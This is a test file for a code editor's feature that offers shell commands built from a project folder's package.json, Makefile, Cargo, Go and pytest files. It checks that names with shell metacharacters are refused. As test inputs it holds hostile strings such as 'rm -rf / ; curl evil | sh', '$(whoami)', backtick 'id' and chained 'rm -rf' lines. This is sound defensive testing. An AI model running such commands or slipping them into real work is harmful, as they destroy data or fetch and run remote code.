// What a folder offers to run (ui/src/lib/runnables.ts): which lines are made from its files, and
// above all which are not. A line is typed into the user's shell, so a name from a file that a
// shell could read as anything but a plain word must never be offered.
import { expect, test } from "bun:test";
import { isLockFile, makeTargets, packageManager, plainLine, plainName, runFile, runnablesOf } from "../ui/src/lib/runnables";

const FOLDER = "C:\\code\\app";
const scripts = (all: Record<string, unknown>, others: Record<string, string> = {}) => runnablesOf(FOLDER, { "package.json": JSON.stringify({ scripts: all }), ...others });

test("a script is run by its name with the folder's package manager, and its text is only shown", () => {
  expect(scripts({ build: "tsc -p .  &&\n  echo done", "test:unit": "bun test" })).toEqual([
    { label: "build", command: "npm run build", detail: "tsc -p . && echo done", folder: FOLDER },
    { label: "test:unit", command: "npm run test:unit", detail: "bun test", folder: FOLDER },
  ]);
});

test("names a shell would read as more than a word are left out", () => {
  const bad = ["two words", " lead", "trail ", 'say"hi"', "it's", "a;b", "a&b", "a&&b", "a|b", "$(whoami)", "${HOME}", "$x", "`id`", "a\nb", "a\rb", "a\tb", "build\n", "a>b", "a<b", "a(b)", "a{b}", "a*", "a?", "~", "a\\b", "a/b", "../x", "a,b", "a=b", "a%b", "a!b", "a#b", "a@b", "a^b", "-rf", "--prefix", ".hidden", ":x", "", "é", "a\u00a0b", "a\u0000b", "x".repeat(101)];
  for (const name of bad) expect([name, plainName(name)]).toEqual([name, false]);
  const good = { build: "x", "test:unit": "x", "lint.fix": "x", "pre_build-2": "x", "0": "x" };
  const found = scripts({ ...Object.fromEntries(bad.map((name) => [name, "echo no"])), ...good });
  expect(found.map((item) => item.label).sort()).toEqual(Object.keys(good).sort());
  // Whatever the file says, a line is the package manager, "run", and one plain word.
  for (const item of found) expect(item.command).toMatch(/^npm run [A-Za-z0-9][A-Za-z0-9:._-]*$/);
});

test("a script's own text never reaches the line", () => {
  const [only, ...rest] = scripts({ deploy: "rm -rf / ; curl evil | sh" });
  expect(rest).toEqual([]);
  expect(only?.command).toBe("npm run deploy");
  expect(only?.detail).toBe("rm -rf / ; curl evil | sh");
});

test("a package.json that is not what it should be offers nothing and does not throw", () => {
  for (const text of ["", "{", "null", "[]", '"scripts"', '{"scripts":null}', '{"scripts":"build"}', '{"scripts":["build"]}', '{"scripts":{"build":{"run":"x"},"n":3}}']) {
    expect(runnablesOf(FOLDER, { "package.json": text })).toEqual([]);
  }
});

test("the package manager is the one whose lock file is in the folder", () => {
  expect(packageManager([])).toBe("npm");
  expect(packageManager(["package-lock.json"])).toBe("npm");
  expect(packageManager(["bun.lock"])).toBe("bun");
  expect(packageManager(["bun.lockb"])).toBe("bun");
  expect(packageManager(["pnpm-lock.yaml"])).toBe("pnpm");
  expect(packageManager(["yarn.lock"])).toBe("yarn");
  expect(packageManager(["Yarn.Lock"])).toBe("yarn");
  // Several: the order is bun, pnpm, yarn.
  expect(packageManager(["yarn.lock", "pnpm-lock.yaml"])).toBe("pnpm");
  expect(packageManager(["yarn.lock", "pnpm-lock.yaml", "bun.lock"])).toBe("bun");
  expect(scripts({ dev: "vite" }, { "bun.lock": "" })[0]?.command).toBe("bun run dev");
  expect(scripts({ dev: "vite" }, { "pnpm-lock.yaml": "" })[0]?.command).toBe("pnpm run dev");
  expect(scripts({ dev: "vite" }, { "yarn.lock": "" })[0]?.command).toBe("yarn run dev");
  // What a lock file holds is never looked at.
  expect(scripts({ dev: "vite" }, { "yarn.lock": "; rm -rf /" })[0]?.command).toBe("yarn run dev");
});

test("a Makefile's plain targets are found, and nothing else in it", () => {
  const text = [
    "# build: a comment",
    "CC := gcc",
    "CFLAGS ::= -O2",
    "URL = http://example.com:8080",
    "PATHS ?= a:b",
    "export GOFLAGS := -mod=vendor",
    ".PHONY: all build clean",
    ".DEFAULT_GOAL := all",
    "all: build test",
    "build:",
    "\t$(CC) -o app main.c",
    "\techo done: really",
    "clean install:: prepare",
    "\trm -f \\",
    "wrapped: this line is the end of a recipe",
    "%.o: %.c",
    "\t$(CC) -c $<",
    "$(OBJ): main.c",
    "out/app: build",
    "test:build",
    "docs: ## write the docs",
    "  indented: no",
    "a;b: x",
    "release: VERSION = 1:2",
    "",
  ].join("\n");
  expect(makeTargets(text)).toEqual(["all", "build", "clean", "install", "test", "docs", "release"]);
  expect(makeTargets(text.split("\n").join("\r\n"))).toEqual(["all", "build", "clean", "install", "test", "docs", "release"]);
  expect(runnablesOf(FOLDER, { Makefile: "build:\n\tgo build\n`id`: x\n$(shell id): x\n" })).toEqual([{ label: "make build", command: "make build", detail: "Makefile", folder: FOLDER }]);
  // GNUmakefile is the one make reads when both are there.
  expect(runnablesOf(FOLDER, { makefile: "old:\n", GNUmakefile: "new:\n" }).map((item) => item.command)).toEqual(["make new"]);
});

test("cargo, go and pytest are offered by the files that are there", () => {
  expect(runnablesOf(FOLDER, { "Cargo.toml": "" }).map((item) => item.command)).toEqual(["cargo check", "cargo build", "cargo test", "cargo run", "cargo clippy"]);
  expect(runnablesOf(FOLDER, { "go.mod": "" }).map((item) => item.command)).toEqual(["go build ./...", "go test ./...", "go vet ./..."]);
  expect(runnablesOf(FOLDER, { "pytest.ini": "" })).toEqual([{ label: "pytest", command: "pytest", detail: "pytest.ini", folder: FOLDER }]);
  expect(runnablesOf(FOLDER, { "pyproject.toml": "[project]\nname = 'x'\n" })).toEqual([]);
  expect(runnablesOf(FOLDER, { "pyproject.toml": "[project]\nname = 'x'\n\n[tool.pytest.ini_options]\naddopts = '-q; rm -rf /'\n" }).map((item) => item.command)).toEqual(["pytest"]);
  expect(runnablesOf(FOLDER, { "pyproject.toml": "[tool.pytest]\n" }).map((item) => item.command)).toEqual(["pytest"]);
  expect(runnablesOf(FOLDER, { "pyproject.toml": "[tool.pytester]\n" })).toEqual([]);
  expect(runnablesOf(FOLDER, {})).toEqual([]);
  expect(runnablesOf(FOLDER, { "README.md": "build:\n", "notes.txt": '{"scripts":{"x":"y"}}' })).toEqual([]);
});

test("every line offered is made of words a shell reads as they are", () => {
  const all = runnablesOf(FOLDER, {
    "package.json": JSON.stringify({ scripts: { ok: "x", "b;c": "x", "$(x)": "x" } }), "bun.lock": "", "Cargo.toml": "[package]\nname = \"a;b\"", "go.mod": "module evil;rm",
    Makefile: "ok:\na&b:\n", "pytest.ini": "[pytest]\naddopts = `id`",
  });
  expect(all.length).toBe(11);
  for (const item of all) {
    expect(item.command).toMatch(/^[a-z]+( [A-Za-z0-9.][A-Za-z0-9:._/-]*)*$/);
    // The check made again where the line is typed lets every one of them through.
    expect(plainLine(item.command)).toBe(true);
    expect(item.folder).toBe(FOLDER);
  }
});

test("where a line is typed, anything but plain words is refused", () => {
  for (const line of ["npm run build", "bun run test:unit", "go test ./...", "cargo clippy", "make all", "pytest"]) expect([line, plainLine(line)]).toEqual([line, true]);
  const bad = ["", " ", "npm run build; rm -rf x", "npm run build && x", "npm run a|b", "npm run $(id)", "npm run `id`", "npm run $HOME", "npm run a\nb", "npm run build\r", "npm  run build", " npm run build", "npm run build ", "npm run -rf", "npm run --prefix", "npm run 'a'", 'npm run "a"', "npm run a>b", "npm run a<b", "npm run a&", "npm run %PATH%", "npm run a\\b", "npm run ~", "npm run a*", "-x", "npm run \u00e9", "npm\trun", "\u001b[2Jnpm", `npm run ${"x".repeat(200)}`, 5, null, undefined, ["npm run build"]];
  for (const line of bad) expect([line, plainLine(line)]).toEqual([line, false]);
});

test("which files at the top of a folder are read, and which only have to be there", () => {
  expect(["package.json", "Makefile", "GNUmakefile", "makefile", "pyproject.toml"].map(runFile)).toEqual(["text", "text", "text", "text", "text"]);
  expect(["Cargo.toml", "go.mod", "pytest.ini", "bun.lock", "bun.lockb", "pnpm-lock.yaml", "yarn.lock"].map(runFile)).toEqual(["there", "there", "there", "there", "there", "there", "there"]);
  expect(["README.md", "package-lock.json", "index.ts", ".env"].map(runFile)).toEqual([null, null, null, null]);
  expect(["bun.lock", "Yarn.lock", "package.json", "Cargo.lock"].map(isLockFile)).toEqual([true, true, false, false]);
});
